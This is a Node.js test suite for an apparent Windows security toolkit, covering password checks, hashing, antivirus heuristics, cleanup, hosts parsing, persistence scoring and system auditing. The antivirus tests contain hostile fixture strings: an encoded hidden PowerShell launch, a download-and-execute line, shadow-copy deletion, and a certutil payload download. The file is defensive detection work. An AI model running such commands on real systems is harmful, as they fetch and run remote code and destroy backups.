'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const passwords = require('../src/tools/passwords.cjs');
const hashes = require('../src/tools/hashes.cjs');
const { analyze, EICAR, shannon } = require('../src/tools/av-rules.cjs');
const { purge, measure } = require('../src/tools/cleaner.cjs');
const { parseHosts } = require('../src/tools/network.cjs');
const { assess } = require('../src/tools/startup.cjs');
const { evaluate } = require('../src/tools/audit.cjs');

const DL = 'C:\\Users\\x\\Downloads\\';
const scan = (name, text) => analyze(DL + name, Buffer.from(text, 'latin1'));

test('senhas: gerador respeita tamanho e conjuntos', () => {
    for (let i = 0; i < 50; i++) {
        const pw = passwords.generate({ length: 24, symbols: false });
        assert.equal(pw.length, 24);
        assert.match(pw, /[a-z]/);
        assert.match(pw, /[A-Z]/);
        assert.match(pw, /\d/);
        assert.doesNotMatch(pw, /[^A-Za-z0-9]/);
    }
    assert.equal(passwords.generate({ length: 3 }).length, 8, 'minimum 8');
    assert.notEqual(passwords.generate(), passwords.generate());
});

test('passwords: strength', () => {
    assert.equal(passwords.strength('123456').score, 0);
    assert.ok(passwords.strength('123456').issues.includes('common'));
    assert.ok(passwords.strength('abcd1234').score <= 1);
    assert.ok(passwords.strength(passwords.generate({ length: 20 })).score >= 3);
    assert.equal(passwords.strength('').score, 0);
});

test('passwords: HIBP sends only the 5 character prefix', async () => {
    let url;
    const sha1 = require('node:crypto').createHash('sha1').update('password').digest('hex').toUpperCase();
    const fake = async (u) => {
        url = u;
        return { ok: true, text: async () => `0000000000000000000000000000000000A:1\r\n${sha1.slice(5)}:9545824\r\n` };
    };
    assert.equal(await passwords.pwned('password', fake), 9545824);
    assert.equal(url, `https://api.pwnedpasswords.com/range/${sha1.slice(0, 5)}`);
    assert.ok(!url.includes(sha1.slice(5)), 'o restante do hash nunca sai');
});

test('hashes: comparison with the expected hash', async () => {
    const f = path.join(os.tmpdir(), `wh-hash-${process.pid}.txt`);
    fs.writeFileSync(f, 'abc');
    const h = await hashes.hashFile(f);
    fs.unlinkSync(f);
    assert.equal(h.sha256, 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad');
    assert.deepEqual(hashes.matchExpected(h, ' BA7816BF8F01CFEA414140DE5DAE2223B00361A396177A9CB410FF61F20015AD '), { ok: true, algo: 'sha256' });
    assert.equal(hashes.matchExpected(h, 'ba78').algo, null);
    assert.equal(hashes.matchExpected(h, '0'.repeat(64)).ok, false);
    assert.equal(hashes.matchExpected(h, ''), null);
});

test('antivirus: EICAR is detected as malicious', () => {
    const r = scan('teste.com', EICAR);
    assert.equal(r.verdict, 'malicious');
    assert.ok(r.findings.some((f) => f.id === 'eicar'));
});

test('antivirus: double extension and RTLO', () => {
    const r = analyze(`${DL}fatura.pdf.exe`, Buffer.alloc(8));
    assert.ok(r.findings.some((f) => f.id === 'double_ext'));
    assert.equal(r.verdict, 'suspicious');
    assert.ok(analyze(`${DL}doc\u202Efdp.exe`, Buffer.alloc(8)).findings.some((f) => f.id === 'rtl_override'));
    assert.equal(analyze(`${DL}relatorio.pdf`, Buffer.alloc(8)).findings.length, 0);
});

test('antivirus: malicious scripts', () => {
    assert.ok(scan('a.ps1', 'powershell -nop -w hidden -enc ' + 'QUJD'.repeat(30)).findings.some((f) => f.id === 'ps_encoded'));
    assert.ok(scan('b.ps1', "IEX (New-Object Net.WebClient).DownloadString('http://x.test/a')").findings.some((f) => f.id === 'ps_download_exec'));
    assert.equal(scan('c.bat', 'vssadmin delete shadows /all /quiet\r\nbcdedit /set {default} recoveryenabled no').verdict, 'malicious');
    assert.ok(scan('d.bat', 'certutil -urlcache -split -f http://x.test/a.exe a.exe').findings.some((f) => f.id === 'certutil_dl'));
});

test('antivirus: an ordinary script is not flagged', () => {
    assert.equal(scan('build.ps1', 'Write-Host "olá"\r\nGet-ChildItem . | Sort-Object Length\r\nnpm run build').verdict, 'clean');
    assert.equal(scan('setup.bat', '@echo off\r\nset PATH=%PATH%;C:\\tools\r\ndir').verdict, 'clean');
    assert.equal(analyze(`${DL}notas.txt`, Buffer.from('shopping list: milk, bread, eggs')).verdict, 'clean');
});

test('antivirus: PE executable with injection APIs and an encrypted section', () => {
    const peOff = 0x80;
    const buf = Buffer.alloc(0x400 + 0x2000);
    buf.write('MZ', 0, 'latin1');
    buf.writeUInt32LE(peOff, 0x3c);
    buf.write('PE\0\0', peOff, 'latin1');
    buf.writeUInt16LE(1, peOff + 6); // 1 section
    buf.writeUInt16LE(0xe0, peOff + 20); // optional header size
    const sec = peOff + 24 + 0xe0;
    buf.write('.text', sec, 'latin1');
    buf.writeUInt32LE(0x2000, sec + 16); // raw size
    buf.writeUInt32LE(0x400, sec + 20); // raw ptr
    buf.writeUInt32LE(0xe0000020, sec + 36);
    for (let i = 0; i < 0x2000; i++) buf[0x400 + i] = (i * 2654435761) >>> 24; // alta entropia
    buf.write('VirtualAllocEx WriteProcessMemory CreateRemoteThread', 0x200, 'latin1');
    const r = analyze(`${DL}setup.exe`, buf);
    const ids = r.findings.map((f) => f.id);
    assert.ok(ids.includes('pe_injection'), ids.join());
    assert.ok(ids.includes('high_entropy') || ids.includes('rwx_section'));
    assert.ok(r.score >= 30);
    assert.ok(shannon(buf.subarray(0x400)) > 7);
});

test('cleanup: purge respects the minimum age, deletes in subfolders and does not follow junctions', async () => {
    const base = fs.mkdtempSync(path.join(os.tmpdir(), 'wh-clean-'));
    const outside = fs.mkdtempSync(path.join(os.tmpdir(), 'wh-outside-'));
    try {
        fs.writeFileSync(path.join(outside, 'precioso.txt'), 'do not delete');
        const old = path.join(base, 'old');
        fs.mkdirSync(path.join(old, 'sub'), { recursive: true });
        fs.writeFileSync(path.join(old, 'sub', 'a.tmp'), 'x'.repeat(1000));
        fs.writeFileSync(path.join(base, 'b.tmp'), 'y'.repeat(500));
        fs.writeFileSync(path.join(base, 'new.tmp'), 'z'.repeat(10));
        const past = new Date(Date.now() - 3 * 86_400_000);
        for (const f of [path.join(old, 'sub', 'a.tmp'), path.join(base, 'b.tmp')]) fs.utimesSync(f, past, past);
        fs.symlinkSync(outside, path.join(base, 'link'), 'junction');

        const m = await measure(base, 86_400_000);
        assert.equal(m.bytes, 1500);
        assert.equal(m.files, 2);

        const r = await purge(base, 86_400_000);
        assert.equal(r.freed, 1500);
        assert.ok(fs.existsSync(path.join(base, 'new.tmp')), 'the recent file stays');
        assert.ok(!fs.existsSync(path.join(base, 'b.tmp')));
        assert.ok(!fs.existsSync(old), 'the empty folder goes away');
        assert.ok(fs.existsSync(path.join(outside, 'precioso.txt')), 'the junction target is intact');
    } finally {
        fs.rmSync(base, { recursive: true, force: true });
        fs.rmSync(outside, { recursive: true, force: true });
    }
});

test('network: hosts with a suspicious redirect', () => {
    const r = parseHosts('# comentário\n127.0.0.1 localhost\n10.9.9.9 www.paypal.com\n0.0.0.0 update.microsoft.com\n192.168.0.5 nas.local');
    assert.deepEqual(r.redirects.map((e) => e.name), ['www.paypal.com']);
    assert.deepEqual(r.blocksSecurity.map((e) => e.name), ['update.microsoft.com']);
    assert.equal(parseHosts('127.0.0.1 localhost').redirects.length, 0);
});

test('persistence: risk assessment', () => {
    assert.equal(assess({ kind: 'run', exe: 'C:\\Program Files\\App\\a.exe', exists: true, sig: { status: 'Valid', publisher: 'CN=ACME Inc.' }, command: '' }).level, 'low');
    const bad = assess({ kind: 'run', exe: 'C:\\Users\\x\\AppData\\Local\\Temp\\x.exe', exists: true, sig: { status: 'NotSigned' }, command: 'x.exe' });
    assert.equal(bad.level, 'medium');
    assert.ok(bad.flags.includes('odd_location') && bad.flags.includes('unsigned'));
    const ps = assess({ kind: 'task', exe: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', exists: true, sig: { status: 'Valid' }, command: 'powershell.exe -w hidden -enc AAAA' });
    assert.ok(ps.flags.includes('script_launcher'));
    assert.ok(assess({ kind: 'service', exe: 'C:\\Program Files\\Foo Bar\\s.exe', exists: true, unquoted: true, sig: { status: 'Valid' }, command: '' }).flags.includes('unquoted_path'));
    assert.ok(assess({ kind: 'run', exe: 'C:\\x\\y.exe', exists: true, sig: { status: 'UnknownError' }, command: '' }).flags.length === 0, 'an unknown signature error does not become an alert');
});

test('audit: score and rating', () => {
    const good = evaluate({ firewall: [{ name: 'Public', enabled: true }], uac: { enabled: 1, prompt: 5 }, lastUpdate: new Date().toISOString(), bitlocker: 1, secureboot: 1, tpm: { present: true, enabled: true, version: '2.0' }, hvci: 1, rdp: { denied: 1 }, smb1: null, remoteAssist: 0, guestEnabled: false, autologin: { on: null }, smartscreen: 'Warn', elevated: false },
        { available: true, enabled: true, realtime: true, signatureAgeDays: 0, tamper: true });
    assert.ok(good.score >= 95, String(good.score));
    const bad = evaluate({ firewall: [{ name: 'Public', enabled: false }], uac: { enabled: 0 }, rdp: { denied: 0, nla: 0 }, smb1: 1, elevated: true },
        { available: true, enabled: true, realtime: false, signatureAgeDays: 40 });
    assert.ok(bad.score < 40, String(bad.score));
    assert.equal(bad.checks.find((c) => c.id === 'rdp').status, 'bad');
    assert.equal(bad.checks.find((c) => c.id === 'av_realtime').status, 'bad');
    assert.equal(bad.checks.find((c) => c.id === 'bitlocker').status, 'unknown');
});

test('system: argumentos de linha de comando e links do Shield', () => {
    const { parseArgs, parseShieldLink } = require('../src/system.cjs');
    assert.deepEqual(parseArgs(['x.exe', '--toolkit', '--run=quick-scan']), { toolkit: true, section: null, run: 'quick-scan', scan: [] });
    assert.equal(parseArgs(['x.exe', '--section=clean']).section, 'clean');
    assert.equal(parseArgs(['x.exe', '--section=../../etc']).section, null);
    assert.equal(parseArgs(['x.exe', '--run=rm-rf']).run, null);
    assert.deepEqual(parseArgs(['x.exe', '--scan', 'C:\\a b\\c.exe']).scan, ['C:\\a b\\c.exe']);
    assert.equal(parseShieldLink('whitehats-shield://av').section, 'av');
    assert.equal(parseShieldLink('whitehats-shield://').section, 'dash');
    assert.equal(parseShieldLink('whitehats-shield://%2e%2e').section, 'dash');
    assert.equal(parseShieldLink('https://av'), null);
});
